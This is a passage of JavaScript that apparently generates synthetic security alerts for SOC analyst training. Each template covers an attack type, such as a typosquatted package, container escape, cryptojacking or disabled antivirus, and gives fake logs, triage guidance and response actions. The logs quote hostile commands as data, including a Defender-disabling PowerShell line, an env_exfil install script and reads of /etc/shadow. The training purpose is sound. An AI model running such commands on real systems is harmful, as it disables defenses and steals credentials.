    key: 'port-scan', type: 'Reconnaissance', source: 'IDS/IPS', severity: 'Medium', weight: 8,
    gen: (ctx) => {
      const extIp = ext(ctx)
      const intIp = int(ctx)
      const smallCount = rr(3,20)
      const eventCount = rr(200,2000)
      return {
      type: 'Reconnaissance', source: 'IDS/IPS', severity: 'Medium',
      title: pickBag('port-scan', [
      'External port scan against internet-facing range',
      'SYN scan sweeping the perimeter range',
      'Sequential port probing from an external IP (Nmap pattern)',
      'Half-open scan touching many hosts and ports',
      'Pre-attack reconnaissance: wide port sweep',
      'External host mapping the network edge',
    ]),
      description: `IDS flagged a SYN scan from ${extIp} touching ${smallCount} hosts and ${eventCount} ports in 5 minutes — sequential port order, no full connections completed. Classic pre-attack reconnaissance.`,
      srcIP: extIp, dstIP: intIp, srcPort: eport(), dstPort: 0, protocol: 'TCP',
      hostname: 'perimeter', username: 'N/A',
      rawLog: `${logTs(4)} [**] [1:2010937:3] ET SCAN Suspicious inbound to Nmap [**] ${extIp} -> ${intIp} | ports=${eventCount} hosts=${smallCount} scan_type=SYN half_open=true duration=5m syn_rate=${rr(50, 400)}/s`,
      mitreId: 'T1046', mitreName: 'Network Service Discovery', mitreTactic: 'Discovery',
      groundTruth: 'True Positive',
      triageGuide: 'Recon alone rarely harms — the risk is what FOLLOWS it. Was this IP seen attacking later (exploit attempts, brute force)? Block it, and use the scanned port list to verify your exposed surface.',
      why: 'Sequential half-open scanning is hostile mapping of your perimeter. While low-impact itself, it is the standard precursor to targeted exploitation and must be blocked and correlated.',
      actions: ['Block source IP at edge firewall', 'Correlate: any alerts from this IP in the next 24h?', 'Verify scanned ports match intended exposure', 'Feed the IP into the watchlist', 'Document for trend reporting'],
      enrichment: enrichmentFor('scanner'),
      }
    },
  },
  {
    key: 'ddos', type: 'DDoS', source: 'NDR', severity: 'Critical', weight: 4,
    gen: (ctx) => {
      const intIp = int(ctx)
      const victimHost = host(ctx)
      const count = rr(6,60)
      const eventCount = rr(800,12000)
      const count2 = rr(80,95)
      return {
      type: 'DDoS', source: 'NDR', severity: 'Critical',
      title: 'Volumetric DDoS against web tier',
      description: `Inbound traffic to ${victimHost} jumped ${rr(15, 80)}x baseline to ${count} Gbps from ${eventCount} unique sources (botnet signature). SYN + HTTP GET flood mix. Edge links at ${count2}% saturation — customer impact beginning.`,
      srcIP: ext(ctx), dstIP: intIp, srcPort: eport(), dstPort: 443, protocol: 'TCP/UDP',
      hostname: victimHost, username: 'N/A',
      rawLog: `{"ts":"${logTs(0)}","target":"${intIp}:443","pps":${rr(800000, 9000000)},"bps":"${count}G","sources":${eventCount},"vectors":["SYN flood","HTTP GET /?${hex(8)}"],"link_sat":0.${count2},"origin_health":"degraded","mitigation":"standby"}`,
      mitreId: 'T1498', mitreName: 'Network Denial of Service', mitreTactic: 'Impact',
      groundTruth: 'True Positive',
      triageGuide: 'This is availability-impacting NOW. Engage the DDoS scrubbing provider / upstream ISP, apply rate-limits, and start the incident comms bridge. Track: vectors, volume, source geography.',
      why: 'Thousands of coordinated sources saturating links with SYN+GET floods is a botnet volumetric attack. No patch or block-list fixes this at host level — upstream scrubbing is the only effective response.',
      actions: ['Activate DDoS mitigation / scrubbing (provider on-call)', 'Contact upstream ISP for traffic shaping', 'Apply edge rate-limits and SYN cookies', 'Verify origin health, spin up capacity if possible', 'Open incident + stakeholder comms bridge'],
      enrichment: enrichmentFor('clean'),
      }
    },
  },
  {
    key: 'cloud-key', type: 'Cloud Compromise', source: 'CloudTrail', severity: 'High', weight: 5,
    gen: (ctx) => {
      const extIp = ext(ctx)
      return {
      type: 'Cloud Compromise', source: 'CloudTrail', severity: 'High',
      title: 'Exposed AWS key used from unfamiliar region',
      description: `Access key AKIA…${hex(4).toUpperCase()} belonging to the CI/CD role was used from an ASV region never used before. API calls include iam:ListUsers, sts:GetCallerIdentity and an attempted s3:CreateBucket named "${hex(8)}-backup".`,
      srcIP: extIp, dstIP: 'aws-api', srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: 'aws-account-7219', username: 'ci-deploy-role',
      rawLog: `{"event":"CreateBucket","user":"A ROCAI${hex(4).toUpperCase()}","src_ip":"${extIp}","region":"${pick(['ap-southeast-1', 'sa-east-1', 'eu-north-1'])}","mfa":false,"new_region":true,"prior_calls":["ListUsers","GetCallerIdentity"],"tls_fp":"python-botocore","alert":"exposed_key_usage"}`,
      mitreId: 'T1552.007', mitreName: 'Unsecured Credentials: Container API', mitreTactic: 'Credential Access',
      groundTruth: 'True Positive',
      triageGuide: 'CI keys should only ever come from the runner subnet. A new region + discovery calls (ListUsers) + python-botocore UA = key found on a public repo or in a leaked image. Rotate the key, then audit every action it performed.',
      why: 'The key belongs to CI/CD but is used from an external IP in a never-used region with enumeration API calls — the signature of a key leaked to GitHub/public registries being replayed by a scripted attacker.',
      actions: ['Deactivate + rotate the access key immediately', 'Review CloudTrail for ALL actions by this key', 'Check for created persistence (new IAM users/roles/keys)', 'Hunt for the leak source (public repos, images, logs)', 'Enforce IAM conditions: source IP + region allow-list'],
      enrichment: enrichmentFor('malicious'),
      }
    },
  },
  {
    key: 'container-escape', type: 'Container', source: 'K8s Audit', severity: 'Critical', weight: 4,
    gen: (ctx) => {
      const srcIntIp = int(ctx)
      const dstIntIp = int(ctx)
      return {
      type: 'Container', source: 'K8s Audit', severity: 'Critical',
      title: 'Privileged Container Accessing Host Namespace',
      description: `Pod "${hex(6)}-debug" started on k8s-node-05 with privileged:true, hostPID:true and hostPath:/ mounted. Binary inside the pod touched /etc/shadow and read the node's container runtime socket — an in-progress container escape.`,
      srcIP: srcIntIp, dstIP: dstIntIp, srcPort: null, dstPort: 10250, protocol: 'HTTPS',
      hostname: 'k8s-node-05', username: 'system:serviceaccount:dev:deploy-bot',
      rawLog: `{"ts":"${logTs(1)}","kind":"Pod","verb":"create","pod":"${hex(6)}-debug","ns":"dev","sa":"deploy-bot","securityContext":{"privileged":true,"hostPID":true,"hostPath":"/"},"follow_up":["read /etc/shadow","connect /run/containerd/containerd.sock"],"node":"k8s-node-05","verdict":"escape_attempt"}`,
      mitreId: 'T1611', mitreName: 'Escape to Host', mitreTactic: 'Privilege Escalation',
      groundTruth: 'True Positive',
      triageGuide: 'Privileged pods with hostPath:/ are forbidden by policy. Whoever created it is either compromised or reckless. Delete the pod, audit the service account, and check what the runtime socket access could have granted.',
      why: 'Mounting the host root + accessing the container runtime socket gives full host takeover. Combined with a dev service account, this matches a compromised pipeline deploying an escape pod to pivot to node-level access.',
      actions: ['Delete/cordon the pod and drain the node', 'Revoke the deploy-bot service account token', 'Audit admission-controller bypass (why was this allowed?)', 'Check the node for persistence (cron, ssh keys)', 'Rotate node credentials'],
      enrichment: enrichmentFor('clean'),
      }
    },
  },
  {
    key: 'supply-chain', type: 'Supply Chain', source: 'SCA', severity: 'Medium', weight: 4,
    gen: (ctx) => {
      const attackerDomain = dom(ctx)
      return {
      type: 'Supply Chain', source: 'SCA', severity: 'Medium',
      title: 'Typosquatted package pulled into build',
      description: `Dependency scanner flagged package "reqeusts" (typosquat of "requests") added to a service's requirements.txt by commit ${hex(7)} and installed by CI. The package contains a post-install script that reads environment variables and POSTs them to ${attackerDomain}.`,
      srcIP: int(ctx), dstIP: ext(ctx), srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: 'ci-runner-02', username: 'svc_cicd',
      rawLog: `{"scanner":"pypi-sca","pkg":"reqeusts==2.31.0","repo":"payments-api","commit":"${hex(7)}","author":"${user(ctx)}","install_script":"setup.py -> env_exfil('${attackerDomain}')","secret_classes_env":["AWS_*","NPM_*","PYPI_*"],"cve":"none (malicious package)","blocked":false}`,
      mitreId: 'T1195.002', mitreName: 'Supply Chain Compromise: Compromise Software Supply Chain', mitreTactic: 'Initial Access',
      groundTruth: 'True Positive',
      triageGuide: 'A package that phones home with env vars is stealing CI secrets. Block the domain, purge the dependency, and treat every secret in that pipeline as leaked — rotate them all.',
      why: 'Typosquat + post-install env exfiltration is deliberate supply-chain theft. CI environments hold deploy keys and cloud credentials; stealing them grants attackers the pipeline (and the deployed estate).',
      actions: ['Remove the dependency + pin the legit package', 'Block the exfil domain at egress', 'Rotate ALL secrets exposed in that CI environment', 'Identify who/what introduced the commit (account compromise?)', 'Add registry allow-lists to CI'],
      enrichment: enrichmentFor('malicious'),
      }
    },
  },
  {
    key: 'insider-usb', type: 'Insider Threat', source: 'DLP', severity: 'High', weight: 4,
    gen: (ctx) => {
      const victimHost = wkst(ctx)
      const victimUser = user(ctx)
      const eventCount = rr(400,3000)
      const smallCount = rr(1,10)
      return {
      type: 'Insider Threat', source: 'DLP', severity: 'High',
      title: 'Employee mass-copying HR data to USB',
      description: `${victimUser} on ${victimHost} copied ${eventCount} files classified "Employee PII" and "Salary Bands" to removable media (USB serial ${hex(10).toUpperCase()}) over ${rr(20, 90)} minutes. The employee resigned ${smallCount} days ago (termination pending).`,
      srcIP: int(ctx), dstIP: 'local-device', srcPort: null, dstPort: null, protocol: 'USB Mass Storage',
      hostname: victimHost, username: victimUser,
      rawLog: `{"ts":"${logTs(10)}","host":"${victimHost}","user":"${victimUser}","event":"usb_copy","device_serial":"${hex(10).toUpperCase()}","files":${eventCount},"classifiers":["Employee_PII","Salary_Bands"],"bytes":${rr(200, 4000)}000000,"hr_context":"resignation_notice_${smallCount}d_ago","policy":"block_large_pii_copy","action":"logged"}`,
      mitreId: 'T1052.001', mitreName: 'Exfiltration Over Physical Medium: USB', mitreTactic: 'Exfiltration',
      groundTruth: 'True Positive',
      triageGuide: 'Insider cases need HR+legal involvement BEFORE confronting the employee. Confirm the resignation context with HR, quantify what left, and preserve endpoint evidence quietly.',
      why: 'Bulk PII to removable storage right after a resignation is the classic departing-employee data theft pattern. The response must be coordinated with HR/Legal to preserve both evidence and employment-law posture.',
      actions: ['Engage HR + legal BEFORE any user-facing action', 'Quantify exactly which files were copied', 'Recover or image the USB if possible', 'Restrict the account quietly; monitor ongoing access', 'Prepare evidence package for legal'],
      enrichment: enrichmentFor('clean'),
      }
    },
  },
  {
    key: 'priv-esc', type: 'Privilege Escalation', source: 'SIEM', severity: 'High', weight: 5,
    gen: (ctx) => {
      const srcIntIp = int(ctx)
      const dstIntIp = int(ctx)
      const victimHost = host(ctx)
      const victimUser = user(ctx)
      return {
      type: 'Privilege Escalation', source: 'SIEM', severity: 'High',
      title: 'Unexpected sudo-to-root outside change window',
      description: `${victimUser} escalated to root on ${victimHost} via "sudo su -" at ${logTs(5).substring(11)}. No matching change ticket exists, the account has no root duties, and a new SSH authorized_key was added 4 minutes later.`,
      srcIP: srcIntIp, dstIP: dstIntIp, srcPort: eport(), dstPort: 22, protocol: 'SSH',
      hostname: victimHost, username: victimUser,
      rawLog: `${logTs(5)} sudo: ${victimUser} : TTY=pts/2 ; PWD=/tmp ; USER=root ; COMMAND=/bin/su -\n${logTs(4)} sshd: new authorized_key added for root from ${srcIntIp} (user=sshd)\n${logTs(3)} audit: PATH="/tmp/.x/${hex(6)}" exec="${hex(6)}" euid=0`,
      mitreId: 'T1548.003', mitreName: 'Abuse Elevation Control: Sudo and Sudo Caching', mitreTactic: 'Privilege Escalation',
      groundTruth: 'True Positive',
      triageGuide: 'The escalation itself is bad; the authorized_key added RIGHT AFTER is persistence. Check sudoers how the account got root, capture the /tmp/.x binary, and treat the host as compromised.',
      why: 'Root escalation with no ticket, followed immediately by a new root SSH key and execution from a hidden /tmp path, shows an attacker converting access into durable control of the host.',
      actions: ['Remove the rogue authorized_key', 'Capture /tmp/.x binary for analysis', 'Audit sudoers / group membership changes', 'Check auth logs: how did the account first log in?', 'Consider host rebuild if persistence is extensive'],
      enrichment: enrichmentFor('clean'),
      }
    },
  },
  {
    key: 'oauth-abuse', type: 'Account Compromise', source: 'IAM', severity: 'Medium', weight: 4,
    gen: (ctx) => {
      const victimUser = user(ctx)
      const smallCount = rr(1,9)
      return {
      type: 'Account Compromise', source: 'IAM', severity: 'Medium',
      title: 'Delegated OAuth Consent Granted for Mail-Scope Application',
      description: `${victimUser} granted OAuth consent to app " productivity-suite-sync " requesting Mail.Read, Mail.Send and Contacts.Read. Publisher domain is ${smallCount} days old; the consent happened 3 minutes after a phishing URL block on the same user.`,
      srcIP: int(ctx), dstIP: ext(ctx), srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: 'azure-ad / SSO', username: victimUser,
      rawLog: `{"ts":"${logTs(3)}","event":"oauth_consent","user":"${victimUser}","app":"productivity-suite-sync","publisher_domain_age_days":${smallCount},"scopes":["Mail.Read","Mail.Send","Contacts.Read"],"admin_consent":false,"correlated_phish_block":"${logTs(6)}"}`,
      mitreId: 'T1528', mitreName: 'Steal Application Access Token', mitreTactic: 'Credential Access',
      groundTruth: 'True Positive',
      triageGuide: 'The phishing-block correlation is the story: user was phished, then "consented" to a malicious app. The app token survives password resets! Revoke the OAuth grant, not just the session.',
      why: 'OAuth illicit-consent grants attackers a persistent mailbox hook that password resets and MFA do not interrupt, because the app keeps its own valid token. The correlation with a phish on the same user confirms the attack path.',
      actions: ['Revoke the OAuth grant for the app tenant-wide', 'Search mail for forwarding rules created by the app', 'Block the app\'s publisher domain', 'Reset the user\'s credentials + sessions', 'Educate the user on consent screens'],
      enrichment: enrichmentFor('phishing'),
      }
    },
  },
  // ============================================================
  // v14 PLAYBOOK COVERAGE — the 15 detection scenarios from the
  // SOC Analyst Playbook (upload/Final_SOC_Analyst_Playbook.pdf)
  // that had no matching template yet. Scenarios 1-45 of the PDF
  // now all map to at least one template in this library.
  // ============================================================
  {
    key: 'fw-exfil-volume', type: 'Data Exfiltration', source: 'Firewall', severity: 'High', weight: 5,
    gen: (ctx) => {
      const bytesOut = rr(4_200_000_000, 11_800_000_000) // 4.2-11.8 GB
      const bytesIn = rr(28_000_000, 64_000_000) // 28-64 MB — massive outbound skew
      const extIp = ext(ctx)
      const intIp = int(ctx)
      const victimHost = wkst(ctx)
      return {
      type: 'Data Exfiltration', source: 'Firewall', severity: 'High',
      title: 'Massive outbound transfer to unknown external host overnight',
      description: `Firewall volume analytics flagged ${victimHost} sending ${(bytesOut / 1_000_000_000).toFixed(1)} GB outbound to ${extIp}:${rr(8443, 8443)} between 02:04 and 02:31 local — a ${(bytesOut / bytesIn).toFixed(0)}:1 outbound-to-inbound skew against a destination with no business record. The session ran outside backup windows and used an unfamiliar port.`,
      srcIP: intIp, dstIP: extIp, srcPort: eport(), dstPort: 8443, protocol: 'TCP',
      hostname: victimHost, username: user(ctx),
      rawLog: `ts=${logTs(3)} fw type=SESSION action=allow src=${intIp} dst=${extIp}:8443 proto=tcp bytes_out=${bytesOut} bytes_in=${bytesIn} sessions=${rr(3, 9)} started="02:04:11" ended="02:31:47" dst_geo="Frankfurt, DE" dst_asn="AS24940 Hetzner" app="unidentified-tcp" business_owner=none`,
      mitreId: 'T1048', mitreName: 'Exfiltration Over Alternative Protocol', mitreTactic: 'Exfiltration',
      groundTruth: 'True Positive',
      triageGuide: 'Compare bytes_out vs bytes_in (theft skews outbound), resolve the destination ASN, and correlate the exact window with EDR file-read logs — look for an archiver staging files right before the upload started.',
      why: 'A multi-gigabyte one-way push to a never-before-seen cloud host at 2 AM, from a workstation with no data role, matches automated exfiltration staging. Backup jobs run on documented schedules to documented storage — this matches neither.',
      actions: ['Block the destination IP/port at the perimeter immediately', 'Isolate the source host via EDR (preserve memory)', 'Identify the process that opened the session (EDR PID correlation)', 'Audit file-read logs to estimate what was staged', 'Notify data owner + legal for exposure assessment'],
      enrichment: enrichmentFor('malicious'),
      }
    },
  },
  {
    key: 'ti-domain-hit', type: 'C2 Communication', source: 'Web Proxy', severity: 'High', weight: 6,
    gen: (ctx) => {
      const d = dom(ctx)
      const intIp = int(ctx)
      const victimHost = wkst(ctx)
      const victimUser = user(ctx)
      return {
      type: 'C2 Communication', source: 'Web Proxy', severity: 'High',
      title: 'Endpoint contacted domain flagged by threat intelligence',
      description: `Proxy telemetry shows ${victimHost} resolving and connecting to ${d} — flagged by PhishTank and OpenPhish as active credential-harvesting/C2 infrastructure. 1 request was ALLOWED before the category feed updated; 14 subsequent attempts were blocked. DNS records show ${rr(6, 30)} other internal hosts requested the same domain.`,
      srcIP: intIp, dstIP: ext(ctx), srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: victimHost, username: victimUser,
      rawLog: `ts=${logTs(2)} proxy src=${intIp} user=${victimUser} url="https://${d}/auth" action=allowed(1)/blocked(14) category="newly-registered/malware" ti=[PhishTank:active phishing; OpenPhish:credential harvesting] whois_age="${rr(1, 4)} days" resp=200 bytes_out=${rr(1800, 9200)} bytes_in=${rr(400, 2600)} ua="Mozilla/5.0 (Windows NT 10.0; Win64; x64)"`,
      mitreId: 'T1071.001', mitreName: 'Application Layer Protocol: Web Protocols', mitreTactic: 'Command and Control',
      groundTruth: 'True Positive',
      triageGuide: 'One ALLOWED hit means the endpoint got a response before the block — check what came back (payload vs fake login page), which local process made the request, and whether the other requesting hosts resolved it too.',
      why: 'A freshly-registered domain on two independent blocklists answering an endpoint request is hostile infrastructure. The allowed response window is enough for a dropper or credential capture — the host must be treated as potentially compromised, not merely "blocked".',
      actions: ['Block the domain + resolved IP at proxy, firewall and DNS', 'EDR-triage the requesting host (process, downloads, persistence)', 'Pivot on the domain: which other hosts queried it (SIEM DNS search)', 'Sandbox the URL to capture the delivered payload', 'Reset credentials if any auth POST followed the allowed request'],
      enrichment: enrichmentFor('phishing'),
      }
    },
  },
  {
    key: 'cryptojacking', type: 'Resource Hijacking', source: 'EDR', severity: 'Medium', weight: 4,
    gen: (ctx) => {
      const poolPort = pick([3333, 4444, 14444])
      const c2Ip = ext(ctx)
      const victimHost = wkst(ctx)
      const victimUser = user(ctx)
      const durationH = rr(3, 9)
      return {
      type: 'Resource Hijacking', source: 'EDR', severity: 'Medium',
      title: 'Sustained High CPU Usage with External Pool Connection',
      description: `Helpdesk ticket escalated: ${victimUser} reported ${victimHost} "extremely slow". EDR telemetry shows a sustained 94-99% CPU load for ${durationH} hours from an unsigned binary (${hex(6)}.exe) running from AppData\\Local\\Temp, with steady stratum traffic to a mining pool on port ${poolPort}. No user application accounts for the load.`,
      srcIP: int(ctx), dstIP: c2Ip, srcPort: eport(), dstPort: poolPort, protocol: 'TCP',
      hostname: victimHost, username: victimUser,
      rawLog: `ts=${logTs(5)} edr host=${victimHost} event=perf_anomaly cpu_avg=97 cpu_peak=99 duration_h=${durationH} proc="${hex(6)}.exe" pid=${rr(1000, 9999)} path="C:\\Users\\${victimUser}\\AppData\\Local\\Temp\\${hex(6)}.exe" signed=false prevalence="1 host" sock=ESTABLISHED dst=${c2Ip}:${poolPort} proto="stratum (mining)" pool="xmr.pool.support" hashrate="1.2 kH/s" autorun="HKCU Run: ${hex(6)}" ticket="HD-${rr(4000, 4999)}"`,
      mitreId: 'T1496', mitreName: 'Resource Hijacking', mitreTactic: 'Impact',
      groundTruth: 'True Positive',
      triageGuide: 'The complaint is the symptom, not the case: enumerate WHAT consumes the CPU (process name, path, signature), check its network sockets for mining-pool ports (3333/4444/14444), and find how it survives reboots (Run keys, scheduled tasks).',
      why: 'Sustained 90%+ CPU with no user application, an unsigned user-path binary and stratum protocol traffic is a cryptominer (XMRig-family). The attacker monetises stolen compute, and the persistence mechanism means it will return after every reboot until removed.',
      actions: ['Terminate the miner process tree via EDR', 'Remove the persistence (Run key / scheduled task) it created', 'Block the mining pool endpoints at the firewall', 'Trace how the binary arrived (browser download / bundled installer)', 'Confirm normal baselines after cleanup + scan for coin wallet stealers'],
      enrichment: enrichmentFor('malicious'),
      }
    },
  },
  {
    key: 'av-disabled', type: 'Defense Impairment', source: 'EDR', severity: 'High', weight: 3,
    gen: (ctx) => {
      const victimHost = wkst(ctx)
      const victimUser = user(ctx)
      return {
      type: 'Defense Impairment', source: 'EDR', severity: 'High',
      title: 'Windows Defender real-time protection disabled on endpoint',
      description: `EDR health monitoring detected Windows Defender real-time protection turned OFF on ${victimHost} (Event 5001, service start type changed to disabled — Event 7040). The change was executed under ${victimUser} via Set-MpPreference -DisableRealtimeMonitoring $true, ${rr(2, 30)} minutes after a spearphish click on the same host. No change ticket or IT maintenance window matches.`,
      srcIP: int(ctx), dstIP: '10.0.1.15', srcPort: null, dstPort: null, protocol: 'LOCAL',
      hostname: victimHost, username: victimUser,
      rawLog: `ts=${logTs(2)} edr host=${victimHost} event=defense_disabled eid=5001 | eid=7040 service="WinDefend" start_type=disabled actor="${victimUser}" method="powershell Set-MpPreference -DisableRealtimeMonitoring $true" parent="powershell.exe (stdin)" prior_alert="phishing-url-click ${logTs(900)}" change_ticket=NONE av_state=OFF tamper_protection=bypassed(admin)`,
      mitreId: 'T1685', mitreName: 'Disable or Modify Tools', mitreTactic: 'Defense Impairment',
      groundTruth: 'True Positive',
      triageGuide: 'Standard users cannot normally disable AV — if one did, either their account is over-privileged or an attacker escalated. Find what ran BEFORE the disable command (process tree) and assume something is hiding while protection is off.',
      why: 'Disabling real-time protection is the classic pre-stage for payload execution — advanced malware kills the guard dog first. Correlation with a recent phish click on the same host converts this from misconfiguration suspicion to an active intrusion pattern.',
      actions: ['Isolate the host via EDR immediately', 'Force re-enable Defender + restore tampered settings remotely', 'Pull the process tree around the disable command', 'Full scan + hunt for payloads written while AV was off', 'Audit local-admin rights of the executing user'],
      enrichment: enrichmentFor('clean'),
      }
    },
  },
  {
    key: 'dga-callback', type: 'DNS Tunneling', source: 'DNS Security', severity: 'Medium', weight: 5,
    gen: (ctx) => {
      const dga = `${hex(10)}.com`
      const extIp = ext(ctx)
      const intIp = int(ctx)
      const victimHost = wkst(ctx)
      const queryCount = rr(280, 520)
      const windowMin = rr(12, 25)
      const nxdomainPct = rr(88, 97)
      return {
      type: 'DNS Tunneling', source: 'DNS Security', severity: 'Medium',
      title: 'Elevated DNS NXDOMAIN Burst from Single Host',
      description: `Resolver analytics flagged ${victimHost} issuing ${queryCount} DNS queries in ${windowMin} minutes — ${nxdomainPct}% returned NXDOMAIN. Qnames are high-entropy machine-generated strings (${dga.slice(0, 8)}…-style) across rotating TLDs, with one resolution succeeding to ${extIp}. Entropy signature matches Domain Generation Algorithm (DGA) malware.`,
      srcIP: intIp, dstIP: '10.0.1.1', srcPort: eport(), dstPort: 53, protocol: 'UDP',
      hostname: victimHost, username: user(ctx),
      rawLog: `ts=${logTs(3)} dns src=${intIp} qname="${dga}" qtype=A rcode=NXDOMAIN | total_queries=${queryCount} window_min=${windowMin} nxdomain_pct=${nxdomainPct} entropy=4.9 tlds_seen=[com,net,top,xyz,biz] resolved="${dga} → ${extIp} (fresh registration)" action="logged" score=${rr(90, 98)}`,
      mitreId: 'T1568.002', mitreName: 'Dynamic Resolution: Domain Generation Algorithms', mitreTactic: 'Command and Control',
      groundTruth: 'True Positive',
      triageGuide: 'NXDOMAIN storms are the malware guessing most of its generated list — only the registered one resolves. Pivot on the internal host: find the process issuing the queries (Sysmon EID 22), block the resolved IP, and sweep the estate for the same query pattern.',
      why: 'Human browsing does not generate hundreds of random unresolvable domains in minutes. DGA is designed to defeat static blocklists — the attacker shifts C2 daily. The one successful resolution points at live C2 the host is trying to reach right now.',
      actions: ['Block the resolved IP + parent TLD pattern at the resolver', 'Identify the querying process on the host (Sysmon EID 22)', 'Isolate the host and scan for the DGA implant', 'Sinkhole the generated-domain pattern estate-wide', 'Add the DGA regex to DNS-layer detection for other hosts'],
      enrichment: enrichmentFor('c2'),
      }
    },
  },
  {
    key: 'nonstd-port', type: 'C2 Communication', source: 'NDR', severity: 'High', weight: 4,
    gen: (ctx) => {
      const extIp = ext(ctx)
      const intIp = int(ctx)
      const victimHost = wkst(ctx)
      return {
      type: 'C2 Communication', source: 'NDR', severity: 'High',
      title: 'Outbound Connection on Non-Standard Port TCP/6666',
      description: `NDR behavioural model flagged ${victimHost} maintaining a continuous outbound TCP connection to ${extIp}:${rr(6660, 6669)} for ${rr(25, 180)} minutes. Traffic on the port is unencrypted request/response at shell-like cadence (keystroke-sized bursts) — protocol mismatch against the declared service. The destination sits on a bulletproof host ASN.`,
      srcIP: intIp, dstIP: extIp, srcPort: eport(), dstPort: 6666, protocol: 'TCP',
      hostname: victimHost, username: user(ctx),
      rawLog: `ts=${logTs(2)} ndr src=${intIp}:${eport()} dst=${extIp}:6666 proto=tcp state=ESTABLISHED duration_s=${rr(1500, 10800)} bytes_out=${rr(40000, 900000)} bytes_in=${rr(900000, 4200000)} burst_pattern="keystroke-sized bidirectional" encryption=none expected_service=none dst_asn="AS9009 M247 (bulletproof)" action="logged" score=${rr(88, 97)}`,
      mitreId: 'T1571', mitreName: 'Non-Standard Port', mitreTactic: 'Command and Control',
      groundTruth: 'True Positive',
      triageGuide: 'Identify the local process holding the socket (netstat/EDR), check payload cadence (shell bursts vs heartbeat), and verify the destination against TI. Egress on 6666 with interactive bursts is a live operator channel, not an app update.',
      why: 'Legitimate services use registered ports; 6666 egress with bidirectional keystroke-sized bursts and no declared application is a remote shell (reverse TCP). The bulletproof-host ASN — an ISP that ignores abuse reports — removes any benefit of the doubt.',
      actions: ['Kill the connection + block dst IP:port at the firewall', 'Identify + terminate the socket-owning process via EDR', 'Isolate the host and capture memory (interactive operator = hands on keyboard)', 'Hunt for other hosts with 666x/444x egress in the last 30 days', 'Add an egress deny rule for unassigned high ports'],
      enrichment: enrichmentFor('c2'),
      }
    },
  },
  {
    key: 'vpn-takeover', type: 'Account Compromise', source: 'VPN Gateway', severity: 'High', weight: 4,
    gen: (ctx) => {
      const geo = pick(['Moscow, RU', 'Lagos, NG', 'Hanoi, VN'])
      const extIp = ext(ctx)
      const intIp = int(ctx)
      const victimUser = user(ctx)
      const failCount = rr(9, 16)
      const windowMin = rr(3, 6)
      return {
      type: 'Account Compromise', source: 'VPN Gateway', severity: 'High',
      title: 'VPN Authentication Failure Burst Followed by Success',
      description: `VPN gateway logged ${failCount} failed authentication attempts for ${victimUser} within ${windowMin} minutes, followed by a SUCCESSFUL tunnel establishment from the same anonymizer ASN (AS9009 M247, exit ${geo}). The legacy profile this account used has NO MFA enforcement. Post-login, the assigned internal IP began SMB connections toward two file servers.`,
      srcIP: extIp, dstIP: intIp, srcPort: eport(), dstPort: 443, protocol: 'TCP',
      hostname: 'vpn-gateway', username: victimUser,
      rawLog: `ts=${logTs(4)} vpngw event=tunnel_auth user="${victimUser}" attempts_failed=${failCount} window_min=${windowMin} result=SUCCESS src=${extIp} geo="${geo}" asn="AS9009 M247 (anonymizer)" mfa=NOT_ENFORCED(profile:legacy-split-tunnel) assigned_ip=${intIp} post_auth="SMB → file-server-01, \\\\file-server-01\\finance" client="AnyConnect 4.10 (linux)"`,
      mitreId: 'T1133', mitreName: 'External Remote Services', mitreTactic: 'Persistence',
      groundTruth: 'True Positive',
      triageGuide: 'Failures-then-success from one source means the guessing worked. Track the assigned internal IP in firewall logs — what did the tunnel touch first? Disconnect the tunnel session server-side, then reset and enforce MFA on the profile.',
      why: 'A VPN success after a failure burst from an anonymizer, on an MFA-less legacy profile, is a successful credential-guessing attack that hands the attacker a foothold INSIDE the network — indistinguishable from the real user on the wire.',
      actions: ['Terminate the active VPN session + disable the account', 'Force password reset + enforce MFA on the legacy profile', 'Trace the assigned internal IP: every flow it touched', 'Check the file servers for auth + share access from the tunnel', 'Block the anonymizer ASN range at the edge'],
      enrichment: enrichmentFor('malicious', { srcGeo: geo }),
      }
    },
  },
  {
    key: 'log-gap', type: 'Defense Impairment', source: 'SIEM', severity: 'High', weight: 3,
    gen: (ctx) => {
      const victimHost = host(ctx)
      const victimUser = user(ctx)
      const count = rr(38,90)
      return {
      type: 'Defense Impairment', source: 'SIEM', severity: 'High',
      title: 'Telemetry Forwarder Heartbeat Missing on Production Server',
      description: `SIEM ingestion health: ${victimHost} stopped forwarding events ${count} minutes ago (heartbeat lost). The last events before the blackout show service control manager Event 7040 changing the log-forwarder service start type to disabled, executed under ${victimUser}. No network change, outage ticket or reboot correlates with the gap.`,
      srcIP: int(ctx), dstIP: '10.0.1.15', srcPort: eport(), dstPort: 514, protocol: 'UDP',
      hostname: victimHost, username: victimUser,
      rawLog: `ts=${logTs(2)} siem health=source_silent host="${victimHost}" last_event="${logTs(2820)}" gap_min=${count} expected_eps=${rr(40, 140)} current_eps=0 | pre_blackout_event="7040 service=SplunkUniversalForwarder start_type=disabled actor=${victimUser}" network_check="ping OK, udp/514 reachable" outage_ticket=NONE`,
      mitreId: 'T1685.001', mitreName: 'Disable or Modify Tools: Disable or Modify Windows Event Log', mitreTactic: 'Defense Impairment',
      groundTruth: 'True Positive',
      triageGuide: 'Missing logs are a louder alarm than bad logs. Verify whether the host is alive (ping/EDR check), whether the forwarder was stopped by hand, and what happened in the minutes BEFORE the silence — attackers pause logging to work unseen.',
      why: 'A server that normally emits 40-140 events/second emitting ZERO, right after its forwarder service was disabled by an account, is deliberate visibility removal. Even if it proves to be an IT mistake, the gap must be treated as an intrusion window until proven otherwise.',
      actions: ['Verify host is alive + reach it via EDR (out-of-band)', 'Inspect the forwarder service state + event 7040 actor', 'Re-enable forwarding; backfill the gap from local .evtx files', 'Triage all host activity during the blackout window', 'Audit who can stop services on that server'],
      enrichment: enrichmentFor('clean'),
      }
    },
  },
  {
    key: 'log-cleared', type: 'Log Tampering', source: 'SIEM', severity: 'Critical', weight: 2,
    gen: (ctx) => {
      const victimHost = host(ctx)
      const victimUser = user(ctx)
      return {
      type: 'Log Tampering', source: 'SIEM', severity: 'Critical',
      title: 'Windows Security Audit Log Cleared (Event ID 1102)',
